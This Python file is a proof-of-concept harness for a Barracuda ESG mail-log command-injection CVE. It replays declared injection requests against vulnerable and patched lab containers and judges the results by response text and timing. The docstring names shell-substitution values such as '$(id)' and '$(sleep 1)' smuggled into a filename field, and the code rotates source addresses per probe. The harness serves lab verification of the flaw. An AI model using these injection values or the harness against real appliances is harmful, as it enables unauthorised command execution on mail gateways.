#!/usr/bin/env python3
r"""PoC harness for the CVE-2026-151754 lane (Barracuda ESG mail-log command injection).

One job: replay the requests the lane's own table declares against one running arm and prove the answer
is the answer `app/arms/<arm>.json` predicts. The in-process model the container was built from and the
transcript this file writes are both rendered from gen_store_entry.py, which is the property
lab/iis-145705 and lab/dlink-151073 record the importance of - the store may only claim what the running
victim really answers, and the only way to know is to ask it.

    ./poc.py show                             # print the store entry this lane ships
    ./poc.py run   --arm vuln                 # probe a running vuln arm; write a run directory
    ./poc.py run   --arm vuln --run <dir>     # write into an existing directory (the A/B harness's)
    ./poc.py check --arm vuln --url http://10.20.0.226:8174     # print, don't write
    ./poc.py verdict                          # print what the newest run on disk proves

What makes the CVE proven, and how this measures it
---------------------------------------------------
The vulnerability is that a value the endpoint took from a mail-log line is placed into an OS command
without quoting. So the proof is not "the response contains the word id"; it is that the *command the
endpoint built* is visible in the response and that command's *own output* is inside the filename -
`cat: can't open '/var/log/mailq/uid=0(root)': No such file or directory` on the vuln arm, which only
execution could produce, versus `cat: can't open '/var/log/mailq/$(id)': ...` on the patched arm, which
is what a quoted value gives you. The `PAYLOAD_ROWS` families (command substitution, backticks, command
chaining, each in raw and percent-encoded spelling) are all probed, and the `$(sleep 1)` family is
judged on duration rather than text, which is what catches a server that fabricated an answer without
running anything.

Source addresses (lab/micollab-146888/gw-ab.py, lab/apps/php.md, the pinned contract in
tests/unit/test_gw_ab.py): the gateway memoises the quarantined peer for `map_memo_ttl = 300`, so every
probe is sent from its own loopback address (`bind_source_for(index)` -> `127.0.0.(index//250+2).
(index%250+2)`, capped at index 63499 because a higher one would need a fifth octet). Probing twice from
one address is how a lane reports "the rule answered everything" after the rule answered one request.
"""

import argparse
import datetime
import glob
import hashlib
import http.client
import json
import os
import sys
import time

try:
    import gen_store_entry as GEN
except ImportError:  # invoked from the repository root
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import gen_store_entry as GEN

LANE = os.path.dirname(os.path.abspath(__file__))
CVE = GEN.CVE
# data/lab/poc-runs/<CVE>-<UTC stamp>: the directory bin/exploit-status.py accepts as evidence (the
# three allowed roots are sessions/, poc-runs/, smuggle-runs/) and the one the manifest cites.
RUNS_ROOT = os.path.normpath(os.path.join(LANE, "..", "..", "data", "lab", "poc-runs"))
DECLARED_ROWS = GEN.ROUTES
ROW_FORMAT = "  %-6s %-8s %-34s %3d %8dB  %s  %s [%s]%s"
SOURCE_FORMAT = "127.0.%d.%d"
SOURCE_MAX_INDEX = 63499
DECEPTION_HEADER = "x-fleet-filter-deception"
VICTIM_SERVER = "BarracudaWebServer"
CURL_TIMEOUT = 30


def sha256(path_or_text):
    """Hash a file's bytes, or a bytes/string argument as given (lab/iis-145705/gw-ab.py's contract)."""
    if isinstance(path_or_text, (bytes, bytearray)):
        return hashlib.sha256(bytes(path_or_text)).hexdigest()
    if os.path.isfile(str(path_or_text)):
        with open(str(path_or_text), "rb") as handle:
            return hashlib.sha256(handle.read()).hexdigest()
    return hashlib.sha256(str(path_or_text).encode("utf-8", "replace")).hexdigest()


def probe_source(index):
    """The pinned source address for probe `index` (one per probe, see the module docstring)."""
    if index > SOURCE_MAX_INDEX:
        raise ValueError("poc.py: source index %d exceeds %d (would need a fifth octet)"
                         % (index, SOURCE_MAX_INDEX))
    return SOURCE_FORMAT % (index // 250 + 2, index % 250 + 2)


def bind_source_for(index, url):
    """The address to send probe `index` from, or None when the target is not reachable from one.

    Loopback targets (a gateway listener on 127.0.0.1) get a distinct address per probe; a remote
    victim (http://10.20.0.226:8174) gets no explicit source, because binding a socket to
    127.0.0.55 and connecting over eth0 is a martian source the kernel refuses.
    """
    host = url.partition("://")[2].split("/")[0].rpartition(":")[0]
    if not (host.startswith("127.") or host == "localhost"):
        return None
    return probe_source(index)


def classify(status, headers, body):
    """What answered: the gateway, the origin, or something that must not be reported as a pass."""
    if DECEPTION_HEADER in headers:
        return "gateway-inline:%s" % headers[DECEPTION_HEADER]
    if headers.get("server", "").startswith(VICTIM_SERVER):
        return "origin-%d" % status
    return "not-the-vhost-answer"


def ask(base, method, target, index=0, timeout=CURL_TIMEOUT):
    """One request to `base`, from the address probe `index` deserves; returns the row's fields.

    One implementation, shared by the direct run (`check`, `exploit`, `run`) and the gateway A/B
    (`gw-ab.py`), because the harness that measures the exploit and the harness that measures the
    gateway must send the identical request (lab/iis-145705, lab/dlink-151073). `http.client` rather
    than `curl`: the headers come back as a dict instead of a stream that has to be split off stdout
    (friction-146: curl's `-w` output glued onto a body with no trailing newline reads as a different
    response), and `source_address` is how the per-probe loopback address is requested.
    """
    url = "%s%s" % (base.rstrip("/"), target if target.startswith("/") else "/" + target)
    scheme, _, rest = url.partition("://")
    authority = rest.split("/")[0]
    path = url[len(scheme) + 3 + len(authority):]
    if ":" in authority:
        host, _, port_text = authority.rpartition(":")
        port = int(port_text)
    else:
        host, port = authority, (443 if scheme == "https" else 80)
    source = bind_source_for(index, base)
    started = time.monotonic()
    try:
        if scheme == "https":
            connection = http.client.HTTPSConnection(host, port, timeout=timeout,
                                                     source_address=(source or "", 0))
        else:
            connection = http.client.HTTPConnection(host, port, timeout=timeout,
                                                    source_address=(source or "", 0))
        connection.request(method, path or "/",
                           headers={"Host": authority, "User-Agent": "curl/8.14.1", "Accept": "*/*"})
        response = connection.getresponse()
        payload = response.read()
        headers = {k.lower(): v for k, v in response.getheaders()}
        status = response.status
        connection.close()
    except (OSError, http.client.HTTPException) as exc:
        return {"status": 0, "ms": int(round((time.monotonic() - started) * 1000)), "body": "",
                "error": str(exc), "class": "no-response", "headers": {}, "sha256": ""}
    body_text = payload.decode("utf-8", "replace")
    return {"status": status, "ms": int(round((time.monotonic() - started) * 1000)), "body": body_text,
            "error": "", "class": classify(status, headers, body_text), "headers": headers,
            "sha256": sha256(body_text)}


def row_line(spec_row, result):
    """The pinned row format (lab/iis-145705/gw-ab.py): the deception suffix only for inline classes.

    `spec_row` is the declared row (`method`, `target`, and `variant`/`kind` when the caller has them)
    and `result` is what `ask` returned. The format is shared so a run written by this lane and a run
    written by the pinned harness are diffable.
    """
    kind = spec_row.get("kind") or (spec_row.get("variant")
                                    or ", ".join(spec_row.get("declared_by", [])) or "app-surface")
    protocol = "HTTP/1.1"
    suffix = ""
    if result.get("class", "").startswith("gateway-inline"):
        suffix = " %s" % result["class"].split(":", 1)[1] if ":" in result["class"] else ""
    return ROW_FORMAT % (spec_row["method"], protocol, spec_row.get("target", spec_row.get("request")),
                         result.get("status", 0), result.get("bytes", len(result.get("body", ""))),
                         (result.get("sha256") or "")[:12], result.get("class", "no-response"), kind,
                         suffix)


def arm_spec(arm):
    with open(GEN.arm_spec_path(arm), encoding="utf-8") as handle:
        return json.load(handle)


def default_url(arm):
    return "http://%s:%s" % (GEN.ARMS[arm]["ip"], GEN.ARMS[arm]["port"])


def check_expectation(expect, result):
    """Compare one measured response with the expectation the generator wrote for this arm."""
    problems = []
    if result["status"] != expect["status"]:
        problems.append("status %s != expected %s" % (result["status"], expect["status"]))
    for needle in expect.get("contains", []):
        if needle not in result["body"]:
            problems.append("body lacks %r" % needle[:80])
    for needle in expect.get("not_contains", []):
        if needle in result["body"]:
            problems.append("body contains %r, which this arm must not print" % needle[:80])
    if "min_ms" in expect and result["ms"] < expect["min_ms"]:
        problems.append("answered in %dms, expected >=%dms" % (result["ms"], expect["min_ms"]))
    if "max_ms" in expect and result["ms"] > expect["max_ms"]:
        problems.append("answered in %dms, expected <=%dms" % (result["ms"], expect["max_ms"]))
    return problems


def collect(arm, url):
    """Ask a live arm every request its spec declares; return (spec, [row records])."""
    spec = arm_spec(arm)
    rows = []
    for index, entry in enumerate(spec["rows"]):
        result = ask(url, entry["method"], entry["request"], index=index)
        problems = check_expectation(entry["expect"], result)
        rows.append({"method": entry["method"], "request": entry["request"], "target": entry["request"],
                     "kind": entry["kind"], "declared_by": entry["declared_by"],
                     "variant": ", ".join(entry["declared_by"]),
                     "status": result["status"], "ms": result["ms"],
                     "bytes": len(result["body"]), "sha256": result["sha256"],
                     "class": result["class"], "error": result["error"],
                     "problems": problems, "body": result["body"]})
    return spec, rows


def judge(arm, rows):
    """The verdict for one arm, from the injection rows only (the static rows are not the claim).

    The expectation table decides, not a text search invented here: a row is satisfied when the body,
    the status and the duration all match what the arm's spec predicts for it. `$(sleep 1)` is the case
    a text search gets wrong - the command it runs prints nothing, so the vuln arm's answer to it is
    `cat: read error: Is a directory` (the substitution expands to nothing, so cat is handed the
    directory itself) and the only evidence that it executed is the duration the spec asks for: the
    recorded run answers that row in 1004 ms, the patched arm in 2 ms. So: every
    injection row must satisfy its expectation, and the arm's own signature must be present (an executed
    `uid=` line for the vuln arm, its absence for the patched arm).
    """
    injection = [r for r in rows if r["kind"] == "exploit"]
    if not injection:
        return "NO DATA"
    clean = all(not r["problems"] for r in injection)
    if arm == "vuln":
        executed = [r for r in injection if "uid=" in r["body"]]
        timed = [r for r in injection if "sleep" in r["request"] and r["ms"] >= 900]
        return "VULNERABLE" if clean and executed and timed else "NOT VULNERABLE"
    executed = [r for r in injection if "uid=0(root)" in r["body"]]
    return "NOT VULNERABLE" if clean and not executed else "VULNERABLE"


def check_text(arm, url, spec, rows):
    """Render one collected matrix as text (shared by `check`, `run` and the A/B's --direct)."""
    problems = ["%s %s: %s" % (r["method"], r["request"], p) for r in rows for p in r["problems"]]
    lines = ["CVE-2026-151754 check %s arm (%s) at %s" % (arm, spec["version"], url),
             "image: %s" % GEN.ARMS[arm]["image"],
             "arm spec: %s" % GEN.arm_spec_path(arm),
             "requests: %d (every request the entry declares, replayed in full)" % len(rows),
             "verdict: %s" % judge(arm, rows), ""]
    lines += [row_line(r, {"status": r["status"], "bytes": r["bytes"], "sha256": r["sha256"],
                           "class": r["class"], "ms": r["ms"]}) for r in rows]
    if problems:
        lines += ["", "problems:"] + ["  %s" % p for p in problems]
    return "\n".join(lines) + "\n", problems


def check(arm, url=None):
    """`poc.py check` / `gw-ab.py --direct`: the full matrix as text, plus the problem list."""
    url = url or default_url(arm)
    spec, rows = collect(arm, url)
    return check_text(arm, url, spec, rows)


def exploit(arm, url=None):
    """The exploit rows only - the transcript an export ships as the vulnerability's evidence."""
    url = url or default_url(arm)
    spec, rows = collect(arm, url)
    lines = ["CVE-2026-151754 exploit-direct %s run (%s)" % (arm, spec["version"]),
             "victim: %s" % url, "image: %s" % GEN.ARMS[arm]["image"],
             "arm spec: %s" % GEN.arm_spec_path(arm),
             "requests: %d declared, %d injection rows"
             % (len(rows), sum(1 for r in rows if r["kind"] == "exploit")),
             "verdict: %s" % judge(arm, rows), ""]
    for row in rows:
        if row["kind"] != "exploit":
            continue
        lines.append("%s %s" % (row["method"], row["request"]))
        lines.append(row_line(row, row))
        for line in row["body"].strip().splitlines()[:6]:
            lines.append("  | %s" % line)
        if row["error"]:
            lines.append("  error: %s" % row["error"])
        lines.append("")
    return "\n".join(lines) + "\n"


def run_arm(arm, url=None, out_dir=None, quiet=False):
    """Replay every declared request against one arm and write the run directory's artefacts."""
    url = url or default_url(arm)
    spec, rows = collect(arm, url)
    out_dir = out_dir or make_run_dir(CVE)
    os.makedirs(out_dir, exist_ok=True)
    verdict = judge(arm, rows)
    write({"arm": arm, "url": url, "request_count": len(rows), "rows": rows, "verdict": verdict},
          os.path.join(out_dir, "measured.json"))
    write({"arm": arm, "version": spec["version"], "rows": rows, "verdict": verdict},
          os.path.join(out_dir, "%s.json" % arm))
    write([{"method": r["method"], "target": r["request"], "status": r["status"],
            "declared_by": r["declared_by"]} for r in rows],
          os.path.join(out_dir, "%s.requests.json" % arm))
    text, _ = check_text(arm, url, spec, rows)
    with open(os.path.join(out_dir, "check-%s.txt" % arm), "w", encoding="utf-8") as handle:
        handle.write(text)
    with open(os.path.join(out_dir, "exploit-direct-%s.txt" % arm), "w", encoding="utf-8") as handle:
        handle.write(exploit(arm, url))
    if not quiet:
        sys.stdout.write(text)
        print("wrote %s" % out_dir)
    return out_dir, verdict


def write(payload, path):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        json.dump(payload, handle, indent=2, sort_keys=True)
        handle.write("\n")


def make_run_dir(cve):
    stamp = datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    path = os.path.join(RUNS_ROOT, "%s-%s" % (cve, stamp))
    os.makedirs(path, exist_ok=True)
    return path


def newest_run(cve):
    runs = sorted(glob.glob(os.path.join(RUNS_ROOT, "%s-*" % cve)))
    return runs[-1] if runs else None


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-151754 PoC harness")
    parser.add_argument("command", choices=["show", "run", "check", "exploit", "verdict"])
    parser.add_argument("--arm", choices=["vuln", "patched"], default="vuln")
    parser.add_argument("--url", default=None)
    parser.add_argument("--run", default=None, help="write into this run directory")
    parser.add_argument("--quiet", action="store_true")
    args = parser.parse_args(argv)
    if args.command == "show":
        sys.stdout.write(GEN.render_entry())
        return 0
    if args.command == "verdict":
        run_dir = args.run or newest_run(CVE)
        if not run_dir:
            print("no run directory under %s" % RUNS_ROOT, file=sys.stderr)
            return 1
        for arm in ("vuln", "patched"):
            path = os.path.join(run_dir, "%s.json" % arm)
            verdict = json.load(open(path, encoding="utf-8"))["verdict"] if os.path.exists(path) \
                else "(no transcript)"
            print("%-8s %s" % (arm, verdict))
        print("run: %s" % run_dir)
        return 0
    if args.command == "check":
        text, problems = check(args.arm, args.url)
        sys.stdout.write(text)
        return 0 if not problems else 1
    if args.command == "exploit":
        sys.stdout.write(exploit(args.arm, args.url))
        return 0
    out_dir, verdict = run_arm(args.arm, args.url, out_dir=args.run, quiet=args.quiet)
    return 0 if verdict in ("VULNERABLE", "NOT VULNERABLE") else 1


if __name__ == "__main__":
    raise SystemExit(main())
